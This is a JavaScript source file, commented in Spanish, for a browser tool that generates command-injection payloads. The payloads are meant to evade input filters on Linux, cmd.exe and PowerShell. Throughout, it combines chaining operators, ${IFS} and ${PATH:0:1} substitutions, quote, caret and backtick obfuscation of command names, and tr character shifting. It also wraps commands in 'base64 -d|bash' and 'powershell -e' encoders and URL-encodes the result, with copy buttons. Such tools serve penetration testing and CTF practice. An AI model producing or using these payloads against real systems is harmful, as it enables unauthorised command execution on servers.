/* ===================================================================
   Command Injection — Generador de bypasses combinables
   Todo en el cliente. Nada sale del navegador.
   =================================================================== */
'use strict';

const $  = (s, r = document) => r.querySelector(s);
const $$ = (s, r = document) => [...r.querySelectorAll(s)];
const el = (tag, cls, html) => { const n = document.createElement(tag); if (cls) n.className = cls; if (html != null) n.innerHTML = html; return n; };
const esc = s => String(s).replace(/[&<>"]/g, c => ({ '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;' }[c]));

/* ---------------- codificación ---------------- */
const utf8 = str => new TextEncoder().encode(str);
function b64(str){ let b=''; utf8(str).forEach(x=>b+=String.fromCharCode(x)); return btoa(b); }
function b64utf16le(str){ let b=''; for(const ch of str){ const c=ch.charCodeAt(0); b+=String.fromCharCode(c&0xff,(c>>8)&0xff);} return btoa(b); }
function urlPartial(str){
  return [...str].map(ch=>{
    if(/[A-Za-z0-9_.\-~]/.test(ch)) return ch;
    if(ch===' ') return '%20';
    if(ch==='\t') return '%09';
    if(ch==='\n') return '%0a';
    return [...utf8(ch)].map(b=>'%'+b.toString(16).padStart(2,'0')).join('');
  }).join('');
}
function urlAll(str){ return [...utf8(str)].map(b=>'%'+b.toString(16).padStart(2,'0')).join(''); }
function applyEnc(str, mode){
  switch(mode){
    case 'url':    return urlPartial(str);
    case 'urlall': return urlAll(str);
    case 'url2':   return urlAll(str).replace(/%/g,'%25');
    default:       return str;
  }
}

/* ---------------- toast + copiar ---------------- */
let toastTimer;
function toast(m){ const t=$('#toast'); t.textContent=m; t.classList.add('show'); clearTimeout(toastTimer); toastTimer=setTimeout(()=>t.classList.remove('show'),1400); }
async function copyText(text, btn){
  try{ await navigator.clipboard.writeText(text); }
  catch(e){ const ta=el('textarea'); ta.value=text; ta.style.cssText='position:fixed;opacity:0'; document.body.append(ta); ta.select(); try{document.execCommand('copy');}catch(_){} ta.remove(); }
  toast('Copiado');
  if(btn){ const old=btn.innerHTML; btn.classList.add('ok'); btn.innerHTML='✓ copiado'; setTimeout(()=>{btn.classList.remove('ok'); btn.innerHTML=old;},1200); }
}

/* ---------------- tarjeta de payload ---------------- */
function payloadCard({ title, tag, code, note }){
  const card = el('div','payload');
  const head = el('div','payload-head');
  head.append(el('span','payload-title', esc(title)));
  if(tag) head.append(el('span','payload-tag', esc(tag)));
  const body = el('div','payload-body');
  const codeEl = el('div','payload-code'); codeEl.textContent = code;
  const btn = el('button','copy-btn','⧉ copiar'); btn.addEventListener('click',()=>copyText(code,btn));
  body.append(codeEl, btn); card.append(head, body);
  if(note){ const n=el('div','payload-note'); n.innerHTML=note; card.append(n); }
  return card;
}

/* ===================================================================
   DEFINICIÓN DE TÉCNICAS (por SO)
   =================================================================== */
const OPTS = {
  linux:{
    op:[
      {v:';',  l:'; (secuencia)'},
      {v:'\n', l:'\\n newline (%0a)'},
      {v:'&&', l:'&& (AND)'},
      {v:'&',  l:'& (background)'},
      {v:'|',  l:'| (pipe)'},
      {v:'||', l:'|| (OR)'},
      {v:'`',  l:'`cmd` (substitución)'},
      {v:'$(', l:'$(cmd) (substitución)'},
    ],
    space:[
      {v:'off',    l:'— sin bypass —'},
      {v:'ifs',    l:'${IFS}'},
      {v:'ifs9',   l:'$IFS$9'},
      {v:'brace',  l:'{brace,expansion}'},
      {v:'tab',    l:'tab → %09'},
    ],
    slash:[
      {v:'off',  l:'— sin bypass —'},
      {v:'path', l:'${PATH:0:1}'},
    ],
    name:[
      {v:'off',    l:'— sin ofuscar —'},
      {v:'squote', l:"comillas simples  w''h''o…"},
      {v:'dquote', l:'comillas dobles  w""h""o…'},
      {v:'bslash', l:'backslash  w\\h\\o…'},
      {v:'empty',  l:'$@ vacío  w$@h$@o…'},
      {v:'var',    l:'${z} indefinida  w${z}h…'},
    ],
    enc:[
      {v:'off',    l:'— sin envoltorio —'},
      {v:'b64hs',  l:'base64 + here-string'},
      {v:'b64pipe',l:'base64 | base64 -d | bash'},
      {v:'rev',    l:'reverse (rev)'},
    ],
  },
  cmd:{
    op:[
      {v:'&',  l:'& (secuencia)'},
      {v:'&&', l:'&& (AND)'},
      {v:'|',  l:'| (pipe)'},
      {v:'||', l:'|| (OR)'},
      {v:'\n', l:'\\n newline (%0a)'},
    ],
    space:[
      {v:'off', l:'— sin bypass —'},
      {v:'tab', l:'tab → %09'},
    ],
    slash:[ {v:'off', l:'— n/a en cmd —'} ],
    name:[
      {v:'off',    l:'— sin ofuscar —'},
      {v:'caret',  l:'caret  w^h^o^a^m^i'},
      {v:'dquote', l:'comillas  wh"o"ami'},
      {v:'case',   l:'case mixto  WhOaMi'},
    ],
    enc:[ {v:'off', l:'— sin envoltorio —'} ],
  },
  ps:{
    op:[
      {v:';',  l:'; (secuencia)'},
      {v:'|',  l:'| (pipe)'},
      {v:'&&', l:'&& (PS 7+)'},
      {v:'||', l:'|| (PS 7+)'},
      {v:'\n', l:'\\n newline (%0a)'},
    ],
    space:[
      {v:'off',  l:'— sin bypass —'},
      {v:'btick',l:'`t  (tab PowerShell)'},
      {v:'tab',  l:'tab → %09'},
    ],
    slash:[
      {v:'off',  l:'— sin bypass —'},
      {v:'home', l:'$env:HOMEPATH[0] (= \\)'},
    ],
    name:[
      {v:'off',    l:'— sin ofuscar —'},
      {v:'btick',  l:'backtick  w`h`o`a`m`i'},
      {v:'concat', l:"concat + call  &('wh'+'oami')"},
      {v:'case',   l:'case mixto  WhOaMi'},
    ],
    enc:[
      {v:'off', l:'— sin envoltorio —'},
      {v:'pse', l:'-EncodedCommand (UTF-16LE)'},
    ],
  },
};

const OP_NOTE = {
  ';':'Ejecuta ambos en secuencia (Linux/PS).',
  '\n':'Nueva línea = nuevo comando. En HTTP va como %0a.',
  '&&':'El 2º solo si el 1º tiene éxito.',
  '&':'Ambos; la salida puede mezclarse. En HTTP mándalo como %26.',
  '|':'Pipe: salida del 1º al 2º (suele verse solo el 2º).',
  '||':'El 2º solo si el 1º falla.',
  '`':'Command substitution; el resultado se inserta en el comando.',
  '$(':'Command substitution $( ); equivalente a backticks y anidable.',
};
const NOTE = {
  space:{ off:'', ifs:'IFS = separador interno de campos.', ifs9:'$9 (arg vacío) fuerza la expansión de $IFS.',
    brace:'Brace expansion: la coma separa argumentos, sin espacios.', tab:'Tab (%09) separa argumentos sin espacio literal.',
    btick:'`t es el tab en PowerShell.', home:'' },
  slash:{ off:'', path:'Primer carácter de $PATH es "/".', home:'$env:HOMEPATH[0] = "\\" (barra de Windows).' },
  name:{ off:'', squote:'Comillas vacías rompen la firma del blacklist.', dquote:'Idéntico con comillas dobles.',
    bslash:'\\ antes de cada carácter; la shell lo ignora.', empty:'$@ expande a vacío.', var:'${z} indefinida → vacío.',
    caret:'^ es escape ignorado en cmd.exe.', case:'cmd/PowerShell son case-insensitive.', btick:'El backtick se ignora dentro del token.',
    concat:'Operador de llamada & sobre strings concatenados.' },
  enc:{ off:'', b64hs:'Decodifica con here-string y ejecuta; sin espacios ni "/".',
    b64pipe:'Clásico echo … | base64 -d | bash.', rev:'Invierte la cadena y la ejecuta.',
    pse:'base64 en UTF-16LE, obligatorio para -e.' },
};

/* ===================================================================
   CONSTRUCTORES
   =================================================================== */
function splitLeadAlpha(str){ const m = str.match(/^[A-Za-z]+/); return m ? [m[0], str.slice(m[0].length)] : [null, str]; }

function obfName(name, kind){
  const c = [...name];
  switch(kind){
    case 'squote': return c.join("''");
    case 'dquote': return c.join('""');
    case 'bslash': return c.join('\\');
    case 'empty':  return c.join('$@');
    case 'var':    return c.join('${z}');
    case 'caret':  return c.join('^');
    case 'btick':  return c.join('`');
    case 'case':   return c.map((ch,i)=> i%2?ch.toUpperCase():ch.toLowerCase()).join('');
    case 'concat': { const h=Math.ceil(name.length/2); return `&('${name.slice(0,h)}'+'${name.slice(h)}')`; }
    default:       return name;
  }
}
function obfLeading(str, kind){
  if(kind==='off') return str;
  const [lead, rest] = splitLeadAlpha(str);
  if(!lead) return str;
  if(kind==='concat') return obfName(lead,'concat') + rest;   // &('wh'+'oami') rest
  return obfName(lead, kind) + rest;
}
function slashReplace(str, kind){
  if(kind==='path') return str.replace(/\//g,'${PATH:0:1}');
  if(kind==='home') return str.replace(/\//g,'$env:HOMEPATH[0]');
  return str;
}
function spaceReplace(str, kind){
  switch(kind){
    case 'ifs':   return str.replace(/ /g,'${IFS}');
    case 'ifs9':  return str.replace(/ /g,'$IFS$9');
    case 'tab':   return str.replace(/ /g,'\t');
    case 'btick': return str.replace(/ /g,'`t');
    case 'brace': { const p=str.split(' ').filter(Boolean); return '{'+p.join(',')+'}'; }
    default:      return str;
  }
}
function encodeWrap(cmd, kind){
  switch(kind){
    case 'b64hs':   return `bash<<<$(base64 -d<<<${b64(cmd)})`;
    case 'b64pipe': return `echo ${b64(cmd)}|base64 -d|bash`;
    case 'rev':     return `bash<<<$(rev<<<'${[...cmd].reverse().join('')}')`;
    case 'pse':     return `powershell -e ${b64utf16le(cmd)}`;
    default:        return cmd;
  }
}

/* operador de encadenado: "<prefix><op> <cmd>" */
function chain(prefix, op, cmd){
  if(op==='`')  return `${prefix}\`${cmd}\``;
  if(op==='$(') return `${prefix}$(${cmd})`;
  if(op==='\n') return `${prefix}\n${cmd}`;
  return `${prefix} ${op} ${cmd}`;
}

/* núcleo del comando combinando técnicas */
function buildCore(raw, o){
  let core = raw;
  if(o.enc !== 'off'){
    core = encodeWrap(raw, o.enc);
    if(o.name !== 'off') core = obfLeading(core, o.name);     // ofusca el ejecutor (bash/powershell)
    return { core, encoderUsed:true };
  }
  if(o.name !== 'off')  core = obfLeading(core, o.name);
  if(o.slash !== 'off') core = slashReplace(core, o.slash);
  if(o.space !== 'off') core = spaceReplace(core, o.space);
  return { core, encoderUsed:false };
}

/* ===================================================================
   UI: rellenar selects
   =================================================================== */
function fillSelect(id, list, keep){
  const sel = $('#'+id); const prev = keep ? sel.value : null;
  sel.innerHTML='';
  list.forEach(o=>{ const op=el('option'); op.value=o.v; op.textContent=o.l; sel.append(op); });
  if(prev && list.some(o=>o.v===prev)) sel.value = prev;
}
function populate(keep){
  const os = $('#os').value;
  fillSelect('opOp',    OPTS[os].op,    keep);
  fillSelect('opSpace', OPTS[os].space, keep);
  fillSelect('opSlash', OPTS[os].slash, keep);
  fillSelect('opName',  OPTS[os].name,  keep);
  fillSelect('opEnc',   OPTS[os].enc,   keep);
}

/* ===================================================================
   RENDER COMBINADOR
   =================================================================== */
function readOpts(){
  return {
    os:    $('#os').value,
    op:    $('#opOp').value,
    space: $('#opSpace').value,
    slash: $('#opSlash').value,
    name:  $('#opName').value,
    enc:   $('#opEnc').value,
    url:   $('#opUrl').value,
  };
}
function renderCombiner(){
  const o = readOpts();
  const raw = $('#cmd').value.trim();
  const prefix = $('#prefix').value;

  // notas por opción
  $('#opOpNote').textContent    = OP_NOTE[o.op] || '';
  $('#opSpaceNote').innerHTML   = NOTE.space[o.space] || '';
  $('#opSlashNote').innerHTML   = NOTE.slash[o.slash] || '';
  $('#opNameNote').innerHTML    = NOTE.name[o.name]  || '';
  $('#opEncNote').innerHTML     = NOTE.enc[o.enc]    || '';

  const out = $('#finalPayload'); out.innerHTML='';
  const bd  = $('#finalBreakdown'); bd.innerHTML='';
  if(!raw){ out.append(el('p','muted','Escribe un comando arriba.')); return; }

  const { core, encoderUsed } = buildCore(raw, o);
  const chained = chain(prefix, o.op, core);
  const finalStr = applyEnc(chained, o.url);

  out.append(payloadCard({
    title:'Payload combinado',
    tag: o.url==='none' ? 'crudo' : ({url:'url',urlall:'%xx',url2:'url×2'}[o.url]),
    code: finalStr,
    note: null,
  }));

  // si hay URL-encode, ofrecer también el crudo
  if(o.url!=='none'){
    out.append(payloadCard({ title:'Versión shell (sin codificar)', tag:'crudo', code:chained }));
  }

  // breakdown de técnicas activas
  const chips = [];
  chips.push(`operador <b>${esc(o.op==='\n'?'%0a':o.op)}</b>`);
  if(encoderUsed){
    chips.push(`encoder <b>${esc(labelOf('enc',o.enc))}</b>`);
    if(o.name!=='off') chips.push(`ofusca ejecutor <b>${esc(labelOf('name',o.name))}</b>`);
    chips.push('<span class="dim">el encoder ya evita espacios y «/»</span>');
  } else {
    if(o.name!=='off')  chips.push(`nombre <b>${esc(labelOf('name',o.name))}</b>`);
    if(o.slash!=='off') chips.push(`barra <b>${esc(labelOf('slash',o.slash))}</b>`);
    if(o.space!=='off') chips.push(`espacios <b>${esc(labelOf('space',o.space))}</b>`);
  }
  if(o.url!=='none') chips.push(`url <b>${esc({url:'parcial',urlall:'%xx',url2:'doble'}[o.url])}</b>`);
  bd.innerHTML = chips.map(c=>`<span class="bd-chip">${c}</span>`).join('');

  if(o.space==='tab' && o.url==='none'){
    bd.append(el('div','bd-warn','⚠ El bypass por tab contiene un TAB literal (invisible). Para HTTP elige un URL-encode: saldrá como %09.'));
  }
}
function labelOf(group, v){
  const os=$('#os').value; const found=(OPTS[os][group]||[]).find(x=>x.v===v); return found?found.l:v;
}

/* ===================================================================
   CATÁLOGO: cada técnica por separado
   =================================================================== */
function catGroup(parent, title){
  parent.append(el('div','cat-group-title', title));
  const g = el('div','cat-grid'); parent.append(g); return g;
}
function renderCatalog(){
  const os = $('#os').value;
  const raw = $('#cmd').value.trim() || 'whoami';
  const prefix = $('#prefix').value;
  const out = $('#catalogOut'); out.innerHTML='';
  const defOp = os==='cmd' ? '&' : ';';

  // --- Operadores ---
  let g = catGroup(out,'Operadores de encadenado');
  OPTS[os].op.forEach(op=>{
    g.append(payloadCard({ title:op.l, tag: op.v==='\n'?'%0a':op.v,
      code: chain(prefix, op.v, raw), note: OP_NOTE[op.v]||'' }));
  });

  // --- Espacios ---
  g = catGroup(out,'Bypass de espacios');
  OPTS[os].space.filter(s=>s.v!=='off').forEach(s=>{
    const core = spaceReplace(raw, s.v);
    g.append(payloadCard({ title:s.l, tag:'espacio', code: chain(prefix, defOp, core), note: NOTE.space[s.v]||'' }));
  });

  // --- Barra ---
  if(OPTS[os].slash.some(x=>x.v!=='off')){
    g = catGroup(out,'Bypass de «/»');
    OPTS[os].slash.filter(s=>s.v!=='off').forEach(s=>{
      const core = slashReplace(raw, s.v);
      g.append(payloadCard({ title:s.l, tag:'barra', code: chain(prefix, defOp, core), note: NOTE.slash[s.v]||'' }));
    });
  }

  // --- Nombre del comando ---
  g = catGroup(out,'Ofuscación del nombre del comando');
  OPTS[os].name.filter(s=>s.v!=='off').forEach(s=>{
    const core = obfLeading(raw, s.v);
    g.append(payloadCard({ title:s.l, tag:'blacklist', code: chain(prefix, defOp, core), note: NOTE.name[s.v]||'' }));
  });

  // --- Encoders ---
  if(OPTS[os].enc.some(x=>x.v!=='off')){
    g = catGroup(out,'Encoders / envoltorios');
    OPTS[os].enc.filter(s=>s.v!=='off').forEach(s=>{
      const core = encodeWrap(raw, s.v);
      g.append(payloadCard({ title:s.l, tag:'encoder', code: chain(prefix, defOp, core), note: NOTE.enc[s.v]||'' }));
    });
  }
}

/* ===================================================================
   TR SHIFTER
   =================================================================== */
const AMIN=0x21, AMAX=0x7e;
function trSets(n){
  if(n===0) return null;
  let lo1,hi1,lo2,hi2;
  if(n>0){ lo1=AMIN; hi1=AMAX-n; lo2=AMIN+n; hi2=AMAX; }
  else   { const a=-n; lo1=AMIN+a; hi1=AMAX; lo2=AMIN; hi2=AMAX-a; }
  if(hi1<lo1) return null;
  return { set1:`${String.fromCharCode(lo1)}-${String.fromCharCode(hi1)}`,
           set2:`${String.fromCharCode(lo2)}-${String.fromCharCode(hi2)}` };
}
const info = ch => ({ dec:ch.charCodeAt(0), hex:'0x'+ch.charCodeAt(0).toString(16).padStart(2,'0') });
const visible = ch => ch===' '?'␠':ch==='\t'?'⇥':esc(ch);
function trStat(label,val){ const d=el('div','tr-stat'); d.innerHTML=`<span class="lbl">${label}</span>${val}`; return d; }

function renderTrSingle(){
  const box=$('#trSingleOut'); box.innerHTML='';
  const target=$('#trTarget').value; const n=parseInt($('#trShift').value,10)||0;
  if(!target){ box.append(el('p','muted small','Introduce un carácter objetivo.')); return; }
  const tc=target.charCodeAt(0);
  if(tc<AMIN||tc>AMAX){ box.append(el('div','tr-warn danger',`El objetivo <b>${visible(target)}</b> (0x${tc.toString(16)}) está fuera del rango imprimible <code>0x21–0x7e</code>.`)); return; }
  if(n===0){ box.append(el('div','tr-warn','El desplazamiento no puede ser 0.')); return; }
  const sc=tc-n; const sets=trSets(n);
  if(sc<AMIN||sc>AMAX||!sets){ box.append(el('div','tr-warn danger',`Con <b>${n>0?'+':''}${n}</b> el origen cae fuera del rango. Prueba <b>${tc-1>=AMIN?'+1':'-1'}</b>.`)); return; }
  const src=String.fromCharCode(sc);

  const row=el('div','tr-result-row');
  row.append(trStat('Objetivo',`${visible(target)} <span class="muted">${info(target).hex}</span>`));
  row.append(trStat('Teclea (origen)',`${visible(src)} <span class="muted">${info(src).hex}</span>`));
  row.append(trStat('Desplazamiento',`${n>0?'+':''}${n}`));
  box.append(row);
  if(src==="'") box.append(el('div','tr-warn','El origen es una comilla simple, incómoda en here-string. Prueba otro desplazamiento.'));

  const payload=`$(tr '${sets.set1}' '${sets.set2}'<<<${src})`;
  box.append(payloadCard({ title:`Genera «${visible(target)}»`, tag:`tr ${n>0?'+':''}${n}`, code:payload,
    note:`Teclea <code>${esc(src)}</code> y <code>tr</code> lo desplaza ${n>0?'+':''}${n} → <code>${esc(target)}</code>. Insértalo donde necesites el carácter.` }));
  box.append(payloadCard({ title:'Prueba rápida (echo)', tag:'test', code:`echo $(tr '${sets.set1}' '${sets.set2}'<<<${src})`,
    note:'ejecútalo para verificar que imprime el carácter.' }));
  addEncToggle(box, payload);
}

function renderTrString(){
  const box=$('#trStringOut'); box.innerHTML='';
  const target=$('#trStr').value; const n=parseInt($('#trStrShift').value,10)||0;
  if(!target){ box.append(el('p','muted small','Escribe la cadena objetivo.')); return; }
  if(n===0){ box.append(el('div','tr-warn','El desplazamiento no puede ser 0.')); return; }
  const sets=trSets(n);
  if(!sets){ box.append(el('div','tr-warn danger','Desplazamiento demasiado grande.')); return; }

  let src=''; const bad=[]; let hasSpace=false;
  for(const ch of target){
    const code=ch.charCodeAt(0);
    if(code===0x20){ src+=' '; hasSpace=true; continue; }
    if(code<AMIN||code>AMAX){ bad.push(ch); src+=ch; continue; }
    const s=code-n;
    if(s<AMIN||s>AMAX){ bad.push(ch); src+=ch; continue; }
    src+=String.fromCharCode(s);
  }
  if(bad.length) box.append(el('div','tr-warn',`Sin desplazar con <b>${n>0?'+':''}${n}</b> (fuera de rango): <code>${esc(bad.join(' '))}</code>. Prueba otro desplazamiento.`));
  if(hasSpace)   box.append(el('div','tr-warn','La cadena tiene espacios: <code>tr</code> no los desplaza y hace falta entrecomillar el here-string.'));

  const row=el('div','tr-result-row');
  row.append(trStat('Objetivo',`<code>${esc(target)}</code>`));
  row.append(trStat('Teclea (origen)',`<code>${esc(src)}</code>`));
  row.append(trStat('Desplazamiento',`${n>0?'+':''}${n}`));
  box.append(row);

  const hasQuote=src.includes("'"); const q=hasQuote?'"':"'";
  const srcQ=(hasSpace||hasQuote)?`${q}${src}${q}`:src;
  const sub=`$(tr '${sets.set1}' '${sets.set2}'<<<${srcQ})`;
  box.append(payloadCard({ title:'Substitución (inyecta donde haga falta)', tag:`tr ${n>0?'+':''}${n}`, code:sub,
    note:`produce <code>${esc(target)}</code> a partir de <code>${esc(src)}</code>.` }));
  box.append(payloadCard({ title:'Ejecutar como comando', tag:'exec', code:`bash<<<${sub}`,
    note:'pasa la cadena resultante a bash.' }));
  box.append(payloadCard({ title:'Prueba rápida (echo)', tag:'test', code:`echo ${sub}` }));
  addEncToggle(box, sub);
}

function addEncToggle(box, raw){
  box.append(el('div','muted small','Codificar salida para URL / HTTP:'));
  const wrap=el('div','enc-toggle');
  const result=el('div','payload');
  const modes=[['none','crudo'],['url','url'],['urlall','%xx'],['url2','url×2']];
  const render=mode=>{
    const code=applyEnc(raw,mode); result.innerHTML='';
    const head=el('div','payload-head');
    head.append(el('span','payload-title','salida'));
    head.append(el('span','payload-tag', mode==='none'?'crudo':{url:'url',urlall:'%xx',url2:'url×2'}[mode]));
    const body=el('div','payload-body');
    const c=el('div','payload-code'); c.textContent=code;
    const b=el('button','copy-btn','⧉ copiar'); b.addEventListener('click',()=>copyText(code,b));
    body.append(c,b); result.append(head,body);
  };
  modes.forEach(([m,lbl],i)=>{ const b=el('button', i===0?'sel':'', lbl);
    b.addEventListener('click',()=>{ $$('button',wrap).forEach(x=>x.classList.remove('sel')); b.classList.add('sel'); render(m); }); wrap.append(b); });
  box.append(wrap, result); render('none');
}

/* ===================================================================
   TABLA ASCII
   =================================================================== */
function buildAscii(){
  const t=$('#asciiTable'); t.innerHTML='';
  for(let c=AMIN;c<=AMAX;c++){
    const ch=String.fromCharCode(c);
    const cell=el('div','ascii-cell');
    cell.dataset.char=ch; cell.dataset.dec=c; cell.dataset.hex=c.toString(16);
    cell.innerHTML=`<div class="ascii-char">${esc(ch)}</div><div class="ascii-meta">${c} · 0x${c.toString(16)}</div>`;
    cell.title=`Cargar «${ch}»`;
    cell.addEventListener('click',()=>{ $('#trTarget').value=ch; renderTrSingle(); $('#tr').scrollIntoView({behavior:'smooth',block:'start'}); });
    t.append(cell);
  }
}
function filterAscii(){
  const q=$('#asciiFilter').value.trim().toLowerCase();
  $$('#asciiTable .ascii-cell').forEach(c=>{
    const hit=!q||c.dataset.char.toLowerCase()===q||c.dataset.dec===q||c.dataset.hex===q.replace(/^0x/,'')||('0x'+c.dataset.hex)===q;
    c.style.display=hit?'':'none';
  });
}

/* ===================================================================
   ENCODERS SUELTOS
   =================================================================== */
function toolRow(label,value){
  const r=el('div','tool-row'); r.append(el('span','tl',label));
  const v=el('span','tv'); v.textContent=value; r.append(v);
  const b=el('button','copy-mini','⧉'); b.addEventListener('click',()=>copyText(value,b)); r.append(b); return r;
}
function renderEnc(){
  const s=$('#encIn').value; const box=$('#encOut'); box.innerHTML='';
  box.append(toolRow('url parcial', urlPartial(s)));
  box.append(toolRow('url %xx', urlAll(s)));
  box.append(toolRow('doble url', urlAll(s).replace(/%/g,'%25')));
  let dec=s; try{ dec=decodeURIComponent(s); }catch(e){ dec='(no decodificable)'; }
  box.append(toolRow('decode', dec));
}
function renderB64(){
  const s=$('#b64In').value; const box=$('#b64Out'); box.innerHTML='';
  box.append(toolRow('base64', b64(s)));
  box.append(toolRow('UTF-16LE (PS)', b64utf16le(s)));
  box.append(toolRow('| bash', `echo ${b64(s)}|base64 -d|bash`));
  box.append(toolRow('here-string', `bash<<<$(base64 -d<<<${b64(s)})`));
  box.append(toolRow('PS -e', `powershell -e ${b64utf16le(s)}`));
}

/* ===================================================================
   UI general
   =================================================================== */
function setupUI(){
  const top=$('#toTop');
  window.addEventListener('scroll',()=>top.classList.toggle('show',window.scrollY>500));
  top.addEventListener('click',()=>window.scrollTo({top:0,behavior:'smooth'}));
  $('#resetBtn').addEventListener('click',()=>{ populate(false); renderCombiner(); });
  $$('.top-nav a').forEach(a=>a.addEventListener('click',e=>{
    const id=a.getAttribute('href'); const t=$(id); if(t){ e.preventDefault(); t.scrollIntoView({behavior:'smooth',block:'start'}); }
  }));
}

function renderAll(){ renderCombiner(); renderCatalog(); }

function init(){
  populate(false);
  $('#os').addEventListener('change',()=>{ populate(true); renderAll(); });
  ['opOp','opSpace','opSlash','opName','opEnc','opUrl'].forEach(id=>$('#'+id).addEventListener('change',renderCombiner));
  ['cmd','prefix'].forEach(id=>$('#'+id).addEventListener('input',renderAll));

  ['trTarget','trShift'].forEach(id=>$('#'+id).addEventListener('input',renderTrSingle));
  ['trStr','trStrShift'].forEach(id=>$('#'+id).addEventListener('input',renderTrString));
  renderTrSingle(); renderTrString();

  buildAscii(); $('#asciiFilter').addEventListener('input',filterAscii);
  $('#encIn').addEventListener('input',renderEnc); renderEnc();
  $('#b64In').addEventListener('input',renderB64); renderB64();

  setupUI();
  renderAll();
}
document.addEventListener('DOMContentLoaded', init);
